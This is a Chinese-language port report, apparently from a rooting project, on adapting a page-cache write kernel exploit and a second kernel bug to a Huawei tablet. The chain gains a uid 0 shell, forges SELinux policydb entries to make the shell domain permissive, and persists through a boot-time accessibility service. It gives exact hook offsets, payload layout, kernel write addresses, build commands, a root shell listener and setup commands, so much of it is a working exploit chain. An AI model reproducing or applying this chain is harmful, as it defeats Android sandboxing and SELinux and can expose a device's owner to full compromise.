# BZH-W30（华为平板 C3 / Kirin 710）DirtyFrag 移植报告

> **一句话**：把本仓库的 DirtyFrag（CVE-2026-43284，页缓存写 → hook `libc++.so`）适配到 **HUAWEI BZH-W30**
> （Android 10 / HarmonyOS 2.0.0.110 / kernel 4.14.116 aarch64）——拿到 `u:r:shell:s0` 域的 `uid=0` root shell；
> 再用 **GhostLock（CVE-2026-43499）** 伪造 `policydb.permissive_map` 把 shell type 变 **permissive**；
> 最后用一个 **无障碍服务（AccessibilityService）** 在每次开机时自动重放全链路（绕开华为 iaware 对 `BOOT_COMPLETED` / `JobScheduler` 的拦截）。
> 2026-12-28 真机连续 3 次重启验证：**0 人工操作、锁屏状态下自动完成**。

| 能力 | 状态 | 证据 |
| --- | --- | --- |
| root（DirtyFrag，v26） | ✅ 每次开机自动 | `id` → `uid=0(root) gid=0(root) groups=0(root),3003(inet) context=u:r:shell:s0`，`CapEff=0000007fffffffff`；`dfsh` 监听 `127.0.0.1:12345`；`perf_event_paranoid=0` |
| shell 域 permissive（GhostLock `--perm`） | ✅ 每次开机自动 | `/sys/fs/selinux/policy` 可读（`8c ff 7c f9 08 00 00 00`）；`getenforce` **仍显示 `Enforcing`**（全局 enforcing 位没改，见 §3.5） |
| 持久化（重启不丢） | ✅ | 3 次重启：2 次约 2–3 分钟一轮成功；1 次 GhostLock 卡死 → 120 s hung_task panic → 自动重启后重试成功（§4.4） |

⚠️ **不是 Magisk 级完整 root**：`/system`、`/vendor` 是只读 erofs（dm-verity + BL 锁），不能 remount，没有 su / 模块；被置 permissive 的只有 **shell type（1160）**，其它域仍 Enforcing。见 §6。

---

## 0. 与 NDL-W00 的差异一览

| 项 | NDL-W00（本仓库主线） | BZH-W30（本移植） |
| --- | --- | --- |
| 机型 / SoC | 荣耀 NDL-W00 / 骁龙 680（SM6225，bengal） | 华为 BZH-W30（平板 C3）/ Kirin 710 |
| 系统 | Android 14 / MagicOS 8.0 | Android 10（API 29）/ HarmonyOS 2.0.0.110，user build |
| 内核 | 5.15.149 GKI | 4.14.116（2022-08-19） |
| DirtyFrag hook | `libc++.so+0xacb20`（payload v6，303 B） | `/system/lib64/libc++.so+0x7c0d4`（`strb wzr,[x0]` = `0x3900001f`）→ `0xc1130`（payload 2656 B） |
| one-shot guard | `/dev/df` | `/dev/df24` |
| 域转换 | 子进程写 `/proc/self/attr/exec = u:r:shell:s0` 后 exec sh | 同左 + `setgroups(1,{3003})`，exec 静态 musl `dfsh` |
| init 域副作用 | — | 写 4 个 sysctl：`kptr_restrict=0`、`dmesg_restrict=0`、`perf_event_paranoid=0`、`panic_on_oops=0` |
| SELinux | `setenforce 0` 不可用（EINVAL），shell 域 Enforcing | **GhostLock `--perm` 伪造 `policydb.permissive_map`** → shell type permissive（post-root 自动拉起） |
| 持久化 | 每次重启重新执行（或 MT Root App 一键） | **v27 无障碍服务**：`BootA11yService` 被 system_server 直接 bind，不经 iaware；锁屏即可；失败 panic 重启后自动重试 |

---

## 1. 设备 / 环境（实测）

| 项目 | 值 |
| --- | --- |
| 机型 | HUAWEI BZH-W30（华为平板 C3），arm64-v8a，8 核 |
| 系统 | Android 10（API 29）/ HarmonyOS 2.0.0.110（ENTC141E110R1P1），`user` 构建 |
| 内核 | `4.14.116 #1 SMP PREEMPT Fri Aug 19 03:54:53 CST 2022 aarch64` |
| SELinux | Enforcing；`CONFIG_SECURITY_SELINUX_DEVELOP` 未开 → `setenforce 0` 返回 EINVAL，策略中也没有任何可 setenforce 的 allow |
| 关键内核配置 | `CONFIG_FUTEX_PI=y`、`CONFIG_RT_MUTEXES=y`、`CONFIG_KALLSYMS_ALL=y`、`CONFIG_RANDOMIZE_BASE=y`、`CONFIG_MODULE_SIG_FORCE=y`、`CONFIG_STRICT_KERNEL_RWX=y`、`CONFIG_SLAB_FREELIST_HARDENED=y`、`CONFIG_ARM64_PAN=y`、`CONFIG_DETECT_HUNG_TASK=y`、`DEFAULT_HUNG_TASK_TIMEOUT=120`、`BOOTPARAM_HUNG_TASK_PANIC_VALUE=1`、`PANIC_ON_OOPS_VALUE=1` |
| shell 域 | `CapEff=0000007fffffffff`、`NoNewPrivs=0`、`Seccomp=0`；但策略无 capability allow（写 `/data/local/tmp` 本身被拒，只有 0777 子目录 `/data/local/tmp/df` 可写） |
| 不可用前置 | BL 锁（华为海思无官方解锁）、`MODULE_SIG_FORCE=y`、`/system` `/vendor` 只读 erofs → Magisk / KernelSU / APatch 均装不上 |

运行时初值：`kptr_restrict=2`、`perf_event_paranoid=3`、`dmesg_restrict=1`、KASLR 开启（每 boot 随机 slide）——需要 payload 在 **init 域** 里改掉（§2.2）。

---

## 2. DirtyFrag 适配 → root shell（v26，已落地）

### 2.1 页缓存写（`exp_bzh.c`）

- 触发：App（`bzh.df.MainActivity.go`）用 `IpSecManager` 建 `CRYPT_AES_CBC` transport-mode SA + `UdpEncapsulationSocket`，然后以 `--encap-port/--sender-port/--spi/--aes-key/--mode root` 启动 `lib/arm64-v8a/libdfroot.so`（= `exp_bzh.c` 编译产物）。
- 原语同 NDL-W00：`vmsplice`（24 B 头：SPI+seq+IV）+ `splice`（file 16 B）→ `splice` 到 UDP socket → 内核 ESP-in-UDP 原地 CBC 解密**直写页缓存**（不落盘，dm-verity 无感）。`IV = AES_DEC(key, old_block) XOR desired_block`；`aes256.h` 是最小 AES-256 ECB 单块解密。
- hook 点：`/system/lib64/libc++.so + 0x7c0d4`（`basic_ostream::sentry` 首指令 `0x3900001f strb wzr,[x0]`，写前校验）；payload 放在 `0xc1130`（`PAYLOAD_LEN=2656`，单页 slack），`b` 跳转字 `0x14011417` = `0x14000000 | ((0xc1130-0x7c0d4)>>2)`。
- 收尾：`trigger_orphan()`（double-fork 让 init 尽早点到 sentry）→ `sleep(120)` → 用同一条写通路把 `hook.orig` / `payload.orig`（写前存 `--savedir`）写回，验证 hook word 回到 `0x3900001f`。

### 2.2 payload v26（`payload_v26.S`，2656 B）

`getuid()==0 && gettid()==1`（init 主线程）→ **guard** `openat("/dev/df24", O_WRONLY|O_CREAT|O_EXCL, 0600)`（每 boot 一次性，**不 unlink**）→ `clone(SIGCHLD)`，子进程（init 域）：

1. **立刻写 4 个 sysctl**：`kptr_restrict=0`、`dmesg_restrict=0`、`perf_event_paranoid=0`、`panic_on_oops=0`
   （init 域有 capability；这是后面 GhostLock 拿 KASLR / 不 panic 的前提）
2. `mmap` 0x4000 scratch → 抽象 unix socket `\0dfp0` bind/listen/fork → 孙进程 `accept` 后把 `/proc/kallsyms` 流式回传（诊断/备用）
3. 经 `property_service`（132 B `prop_msg`，**每条消息新建连接**）写诊断属性 `df9.p0..p3`（sock/bind/listen/fork、open rc 等）
4. 父进程：`setgroups(1,{3003})` → 写 `/proc/self/attr/exec` = `u:r:shell:s0` → `execve("/system/bin/sh", ["sh","-c","/data/local/tmp/dfsh"], NULL)`

`dfsh`（`dfsh.c`，静态 musl aarch64）：`127.0.0.1:12345` accept → fork → `/system/bin/sh -i`；日志 `/data/local/tmp/df/dfsh.log`
（uid 0 的 shell 域进程没有 `CAP_DAC_OVERRIDE`，不能自己在 `/data/local/tmp` 建文件 → 日志 / `gl.klog` 都放 0777 的 `/data/local/tmp/df/`。）

`df9` 的 kallsyms 通道（`unixrecv2` 接收）是 v13–v24 时代取 `_head` / slide 的老路；v26 起 GhostLock 自己用 `perf_event_open` 采内核 IP 算 slide，这条通道**不再必需**（20:15 日志里 `received 0 bytes` 仍照常成功）。

### 2.3 结果（实测）

```
uid=0(root) gid=0(root) groups=0(root),3003(inet) context=u:r:shell:s0
u:r:shell:s0
CapEff: 0000007fffffffff   （NoNewPrivs=0  Seccomp=0）
```

接入：`adb forward tcp:12345 tcp:12345` → `python df_shell.py "id; cat /proc/self/attr/current"`。

### 2.4 构建链（复现）

```sh
zig cc -target aarch64-linux-musl -c payload_v26.S -o payload.o
zig ld.lld --image-base=0 -Ttext=0xc1130 -o payload.elf payload.o
python mkblob.py                      # → payload.bin / payload_blob.h（PAYLOAD_OFF=0xc1130, LEN=2656）
zig cc -target aarch64-linux-musl -static -O2 -o libdfroot.so exp_bzh.c   # 需 aes256.h + payload_blob.h
# APK: javac(8) → d8 → aapt2 link（必须放纯 ASCII 路径，中文路径 aapt2 报 failed to open directory）
#      → python repack.py <unsigned.apk> libdfroot.so app_pack.apk
#      → zipalign -f -p 4 → apksigner sign --ks bzh.jks --ks-pass pass:bzhpass --ks-key-alias bzh
```

---

## 3. GhostLock `--perm`：把 shell type 变 permissive（不碰 enforcing 位）

### 3.1 为什么不用 `setenforce`

`CONFIG_SECURITY_SELINUX_DEVELOP` 未开 → 写 `/sys/fs/selinux/enforce` 返回 EINVAL；策略里也没有给 shell 的 setenforce / load_policy 规则。
（⚠️ **此处原来的说法已在 2027-01-03 撤回**：按 `typeattributeset` 展开重扫 NDL-W00 的 5 个 CIL 后，`kernel:security` 上 `setenforce / setstat / load_policy` **任何域都是 0 条**（`init` 只有 `compute_av/compute_create`，`shell` 只有 `check_context/compute_av`，`adbd` 只有 `read_policy`）⇒ NDL-W00 **没有**"从 init 域载入改过的策略"这条路，`open("/sys/fs/selinux/load")` 能打开也不等于有授权。详见 `docs/ghostlock/PERM-PORT-NDL-W00.md` §6。）

### 3.2 原理

`security_compute_av()` 会查 `policydb.permissive_map`（`struct ebitmap`）：

```
if (ebitmap_get_bit(&policydb.permissive_map, scontext->type)) avd->flags |= AVD_FLAGS_PERMISSIVE(1);
```

`avc_denied()` 见 `avd->flags & 1` 就直接放行。所以只要让 **shell 的 type 值（1160）** 命中一个 ebitmap 节点，`u:r:shell:s0` 就成了 per-type permissive —— **全局 enforcing 位不变，`getenforce` 仍显示 `Enforcing`**。

### 3.3 伪造 ebitmap 节点（写原语：`*(target)=value` 与 leaf-zero）

`policydb` 运行期 = `LINK 0xffffff8103be3dc8 + slide`，`permissive_map.node @ +0x1c0`、`highbit @ +0x1c8`。

| 步 | 目标（link 地址 + slide） | 写入 | 说明 |
| --- | --- | --- | --- |
| primer ×3 | `panic_on_oops−8`（`0xffffff81034618a0`） | leaf-zero → `panic_on_oops := 0` | 双保险（v26 payload 已写过一次）。leaf-zero 写法 = `arm_write_inproc(addr-8, 0, 0)` → node{pc=addr-8, right=0, left=0} → rb_erase 的 `!rb_left` 分支 `__rb_change_child(node,NULL,parent=addr-8,…)` → `*(addr) := 0` |
| w0 | `F+8`（`0xffffff810344b898`） | `V = 0xffffff81043f1300` | `maps[0] = V` |
| w1 | `PD+0x1c8`（`0xffffff8103be3f90`） | `W = 0xffffff81043f1380` | `highbit = W` |
| w2 | `PD+0x1c0`（`0xffffff8103be3f88`） | `F = 0xffffff810344b890` | `node = F` |
| wt | `avc_cache_threshold−8`（`0xffffff81034c9c18`） | leaf-zero → 0 | 配合 12× `avc_miss_gen` 冲刷翻转前缓存的拒绝节点 |
| 后验 | 读 `/sys/fs/selinux/policy` | `8c ff 7c f9 08 00 00 00` | 可读 = permissive 生效；`/sys/fs/selinux/access` → `allowed=0x2217ffd flags=1` |

**F 必须是"现成的静态数据"**（不能写小整数：`rb_erase` 会把 `value & ~3` 当父节点解引用，小值直接 fault）：

- `F = 0xffffff810344b890`（`pptp_sk_proto+0xe8`，Image 扫描所得）：`*(u64*)F = 0`（`next=NULL`）、`*(u32*)(F+0x38) = 1152`（`startbit=1152`，节点覆盖 1152..1535 → type 1160 → `maps[0]` 的 bit 8）
- `V = 0xffffff81043f1300`（`uevent_helper` buffer，256 B 全零 .bss；erase 的副作用写 V+8 / V+16，无害）
- `W = 0xffffff81043f1380`（`V+0x80`，`low32` 很大 ≥ 1160 的 highbit）

### 3.4 KASLR slide

payload 在 init 域写的 `perf_event_paranoid=0` 让 shell 域的 `perf_event_open` 恢复可用 → GhostLock 的 `leak_text()` 采内核态 IP → 取最小地址得 `_stext` → `slide = _stext − LINK_STEXT(0xffffff8100081000)`（每 boot 随机）。
例（20:16 那轮）：`F` 运行期 `…84b898`、`PD+0x1c8` 运行期 `…7e3f90`。`/proc/kallsyms` 仍被 SELinux 拒，所以走 perf 而不是 kallsyms。

### 3.5 成功判据 / 状态语义

- **判据 = `/sys/fs/selinux/policy` 可读**（`8c ff 7c f9 08 00 00 00`）；`/sys/fs/selinux/access` 返回 `allowed=2217ffd flags=1`。
- `getenforce` 永远 `Enforcing`（全局 enforcing 位没改，改的只是 `permissive_map`）。
- 状态在内核**静态内存**（F / V / W / PD 都是 .bss 对象）：`timeout 900` 到点杀掉 ghostlock 进程**不影响** permissive —— 实测 20:39:45 被杀（20:39:56 `ps` 只剩 `dfsh`），20:39:56 读 policy 仍可读。
- 只对 **shell type** 生效（`u:r:shell:s0`）；其它域（如 `u:r:untrusted_app`）不受影响。

### 3.6 失败模式（概率性，必须知道）

GhostLock 的 walk 是**抽签**：12-28 当天 6 次 3 成 3 败。失败时 trigger 线程卡在内核 `rt_mutex_adjust_prio_chain` 自旋（R 态、`wchan=0`、`nonvoluntary_ctxt_switches` 走高；`/proc/<tid>/stack` 被 SELinux 拒）→ 120 s 后 `hung_task`（`DEFAULT_HUNG_TASK_TIMEOUT=120`、`BOOTPARAM_HUNG_TASK_PANIC_VALUE=1`）→ **kernel panic 重启**（`sys.boot.reason=kernel_panic,hunstack:_bloomld_tasks`）→ 重启后 a11y 自动重来（等于自带重试）。
未定因观察：y 线程 `waiter_abs` 在 arm 间漂移（`…9058fcf0`→`…8bff7cf0`→`…0058dbcf0`）之后，walk 会"ack 但没落地"（klog `w=0` 但 `open(policy)` 仍 EACCES `errno=13`），再下一次就卡死。

---

## 4. 持久化：v27 无障碍服务（绕开华为 iaware）

### 4.1 走过的死路（都实测）

| 方案 | 结果 |
| --- | --- |
| `BootReceiver`（`LOCKED_BOOT_COMPLETED` / `BOOT_COMPLETED`，directBootAware） | 广播被 **Skipped**（`dumpsys activity broadcasts` 可见）；targetSdk 降到 25 仍被跳 |
| `JobScheduler` 持久周期任务（`BootJobService`） | 到点触发但绑定被拦：`Service starting has been prevented by iaware or trustsbase`（开机 7 分钟仍拦） |
| 平板管家 → 应用启动管理 → 手动管理白名单 | 一度成功 2 次，之后 appstart 缓存被重置即失效（`/data/system/appstart/appstart_cached_setting.list` 中 bzh.df = `bzh.df_1_0_0_0_0_0_0_0_1_1_1_1`，12 个字段语义未知） |

### 4.2 v27 做法

**无障碍服务由 system_server 直接 bind，不经过 iaware**。v27 = v26 +：

- `BootA11yService extends AccessibilityService`：`onServiceConnected()` → `static volatile fired` 只触发一次 → 线程 `dfa11y` → `if (!MainActivity.isDfshAlive()) MainActivity.go(ctx,"root")` → `MainActivity.ensurePerm(ctx)`
- `res/xml/accessibilityservice.xml`（meta-data 必需：typeWindowStateChanged / feedbackGeneric / notificationTimeout 100）
- `AndroidManifest_v27.xml`：versionCode 27 / versionName `27.0-a11y`；`<service android:name=".BootA11yService" exported="true" directBootAware="true" permission="android.permission.BIND_ACCESSIBILITY_SERVICE">` + AccessibilityService intent-filter + meta-data
- `libdfroot.so` 仍是 v26（payload 未改）

启用（adb shell 自带 `WRITE_SECURE_SETTINGS`）：

```sh
adb shell settings put secure enabled_accessibility_services bzh.df/bzh.df.BootA11yService
adb shell settings put secure accessibility_enabled 1
# 验证：dumpsys accessibility | grep -i bound
#   Bound services: Service[label=DFBZH Boot ...]
#   Enabled services: {{bzh.df/bzh.df.BootA11yService}}
```

### 4.3 `ensurePerm()` 的编排（`MainActivity.java`）

1. `isDfshAlive()`（连 `127.0.0.1:12345`，400 ms）——没有就不做
2. `permProbe()`：`cat /sys/fs/selinux/policy >/dev/null 2>&1 && echo P_OK` —— 已可读就返回
3. 删旧 `gl.out / gl.klog / perm_done.txt` → `cd /data/local/tmp/df; (nohup timeout 900 /data/local/tmp/ghostlock_bzh12 --perm > gl.out 2>&1 &)`
4. 每 3 s poll `permProbe()` 最多 30 次；结束时 `tail -4 gl.klog` 打日志

### 4.4 三次重启实测（12-28，全部 0 人工）

| # | 开机 | 事件 | 结果 |
| --- | --- | --- | --- |
| 1 | 20:13 | 锁屏 20:13:53 a11y 拉起 → 20:15:54 `exp exit=0`（`BootA11yService go ok=true`）→ ghostlock → 20:16:12 `perm: DONE (parking)` | ✅ 一轮成功（≈2 min） |
| 2 | 20:18:31 | 20:19:25 `perf_event_paranoid=0`（a11y 已 root）→ 20:19:36 ghostlock → 20:19:40 policy 可读（w0–w2 落地）→ `wt` 卡死 → 20:21:45 hung_task panic | ❌ → 自动重启 |
| 2′ | 20:21:45 起 | 20:22:55 `perf_event_paranoid=0` → 20:24:45 ghostlock → 20:24:54 `perm: DONE` | ✅（重试成功） |

### 4.5 自愈语义

一次开机抽签失败 → 120 s hung_task panic 重启 → a11y 又自动触发 → 再抽一次。能自愈，代价是可能多花几分钟。
若某次开机后没 root：`adb shell logcat -d -s DFBZH | tail -30`、`dumpsys accessibility | grep -i Bound`、`cat /proc/sys/kernel/perf_event_paranoid`（应为 0）。

---

## 5. 复现清单（给下一位）

```sh
# 1) 装 v27（bzh.df，directBootAware）
adb install -r app_signed_v27.apk       # 459,217 B  sha256 0E73E3B9…EBE1B1
# 2) 启用无障碍服务（之后每次开机自动触发）
adb shell settings put secure enabled_accessibility_services bzh.df/bzh.df.BootA11yService
adb shell settings put secure accessibility_enabled 1
# 3) 重启，等 1–3 分钟（失败会 panic 重启再自动重试）
adb reboot; sleep 150
# 4) 验证
adb shell cat /proc/sys/kernel/perf_event_paranoid            # 0
adb forward tcp:12345 tcp:12345
python df_shell.py "id; cat /proc/self/attr/current" 5        # uid=0(root) … u:r:shell:s0
python df_shell.py "head -c 8 /sys/fs/selinux/policy | xxd" 5 # 8cff 7cf9 0800 0000
```

失败排查：`/data/local/tmp/df/gl.klog`（最后一轮）、`/data/local/tmp/df/gl.out`、`logcat -s DFBZH`。
设备端文件：`/data/local/tmp/dfsh`、`/data/local/tmp/ghostlock_bzh12`、`/data/local/tmp/df/`（0777）、`/data/local/tmp/unixrecv2`。

---

## 6. 权限边界（到哪为止）

| 能力 | 状态 |
| --- | --- |
| shell 域 `uid=0` + `CapEff=0000007fffffffff`，任意命令、`/data` 任意读写（含 `/data/system`、`/data/data`） | ✅（permissive 后 dac_override 等 capability 才真正生效） |
| `pm disable-user` / `pm uninstall --user 0` / `pm grant`、`settings`、读 `dmesg` / `/proc/kallsyms` | ✅ |
| `/sys/fs/selinux/policy` 可读；`/sys/fs/selinux/access` 返回 permissive | ✅ |
| 全局 `setenforce 0` / 改 enforcing 位 | ❌（没开 `SELINUX_DEVELOP`；只有 shell type permissive） |
| 写 `/system`、`/vendor`；remount；`insmod` | ❌ 只读 erofs + dm-verity + `MODULE_SIG_FORCE=y` |
| Magisk / KernelSU / APatch / 模块 / 全局 su | ❌（要 BL 解锁或内核写；本机两条都没有） |
| 其它域（`untrusted_app` 等） | ❌ 仍 Enforcing |

> 若要 "真 Magisk 级"：只能走内核写原语（GhostLock 任写已打通 `--perm`；`--root` / `--cede` 在 `ghostlock_bzh.c` 里有实验分支但未成）或 BL 解锁（华为无渠道）。
> 与 PR #1（`feat/selinux-load-policy`，init 域 `setenforce` / `load_policy`）不冲突：本移植的 GhostLock 路线是**已经上机跑通**的那条；#1 若在 NDL-W00 验证成功，BZH-W30 的 init 域也有 selinuxfs 写权限（v11 探针 `open("/sys/fs/selinux/load", O_WRONLY)` = fd 31），两条可叠加。

---

## 7. 本 PR 文件 / 证据 / 链接

| 路径 | 说明 |
| --- | --- |
| `docs/BZH-W30_root_移植报告.md` | 本文 |
| `docs/bzh-w30_log_evidence.txt` | 证据摘录：GhostLock 成功 klog、v27 a11y 启动 logcat、ghostlock 退出后 permissive 仍保留的实测 |
| `exploit/bzh-w30/exp_bzh.c` · `aes256.h` | DirtyFrag 页缓存写本体（hook `libc++.so+0x7c0d4`） |
| `exploit/bzh-w30/payload_v26.S` · `mkblob.py` | init 域 payload（2656 B）与 blob 生成器（`PAYLOAD_OFF=0xc1130`） |
| `exploit/bzh-w30/dfsh.c` · `df_shell.py` | root shell 服务端（127.0.0.1:12345）与主机端测试脚本 |
| `exploit/bzh-w30/v27_a11y/*` | `BootA11yService.java`、`MainActivity.java`（`ensurePerm`）、`BootReceiver.java`、`BootJobService.java`、`AndroidManifest_v27.xml`、`accessibilityservice.xml` |
| `exploit/bzh-w30/AndroidManifest_v26.xml` · `repack.py` | APK 清单（v26 基线）与重打包脚本 |

未随 PR 提交（体积）：**`ghostlock_bzh.c`（6731 行，430 KB；`--perm` 块在 `main()` 的 `--perm` 分支，约 L4611–4674）**、`ghostlock_bzh12`（2.3 MB 静态 ELF）、`app_signed_v27.apk`（459,217 B，sha256 `0E73E3B99A8887193498845AA7C7178329D794FDF8D0C4B956CC55229FEBE1B1`）、`dfsh`、`payload_blob.h`（`mkblob.py` 生成）。
打包件（v27 APK + 完整源码 + 3 份成功 klog + logcat）：`https://aka.doubaocdn.com/s/4sYV3iXzVW`（临时链）。

---

## 8. 参考

- 本仓库：`fzsz-mrjiang32/DirtyFrag-NDL-W00`（DirtyFrag 手法、`libc++.so` sentry hook、shell 域转换）
- GhostLock（CVE-2026-43499）：`R0rt1z2/GhostLock` 思路 + `0ch4/ghostlock-mrx-w09`（Kirin 990 / 4.14.116 移植对照）
- PR #1（`feat/selinux-load-policy`）：init 域 `setenforce` / `load_policy` 路线（未上机）
